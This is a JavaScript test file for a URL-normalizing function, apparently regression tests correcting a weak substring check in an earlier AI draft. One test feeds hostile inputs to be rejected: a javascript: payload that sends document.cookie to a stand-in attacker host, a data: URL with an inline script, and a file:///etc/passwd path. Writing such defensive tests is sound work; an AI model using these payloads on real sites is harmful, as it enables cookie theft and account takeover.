import test from "node:test";
import assert from "node:assert/strict";
import { normalizeUrl, UrlError, MAX_URL_LENGTH } from "../utils/url.js";

// Regression tests for Defect 1 in the AI draft: validation was a substring
// check (url.includes(".")), which passed javascript: payloads and rejected
// dot-free hosts.

test("rejects javascript: and other non-web schemes", () => {
  for (const bad of [
    "javascript:alert(document.cookie)",
    "javascript:fetch('https://evil.example/'+document.cookie)",
    "data:text/html,<script>alert(1)</script>",
    "file:///etc/passwd",
    "ftp://files.example.com/x",
  ]) {
    assert.throws(() => normalizeUrl(bad), UrlError, `should reject ${bad}`);
  }
});

test("accepts dot-free hosts the draft wrongly rejected", () => {
  assert.equal(normalizeUrl("http://localhost:3000/admin"), "http://localhost:3000/admin");
  assert.equal(normalizeUrl("https://intranet/reports"), "https://intranet/reports");
});

test("normalises scheme case, host case and default ports", () => {
  assert.equal(normalizeUrl("HTTP://Example.COM/Path"), "http://example.com/Path");
  assert.equal(normalizeUrl("https://example.com:443/a"), "https://example.com/a");
  assert.equal(normalizeUrl("http://example.com:80/a"), "http://example.com/a");
});

test("upgrades a bare host to https instead of failing", () => {
  assert.equal(normalizeUrl("example.com/pricing"), "https://example.com/pricing");
});

test("strips the fragment so one destination is stored one way", () => {
  assert.equal(normalizeUrl("https://example.com/docs#section-4"), "https://example.com/docs");
});

test("rejects embedded credentials", () => {
  assert.throws(() => normalizeUrl("https://admin:secret@example.com"), UrlError);
});

test("enforces a maximum length", () => {
  const long = `https://example.com/${"a".repeat(MAX_URL_LENGTH)}`;
  assert.throws(() => normalizeUrl(long), UrlError);
});

test("rejects empty input", () => {
  assert.throws(() => normalizeUrl("   "), UrlError);
  assert.throws(() => normalizeUrl(null), UrlError);
});
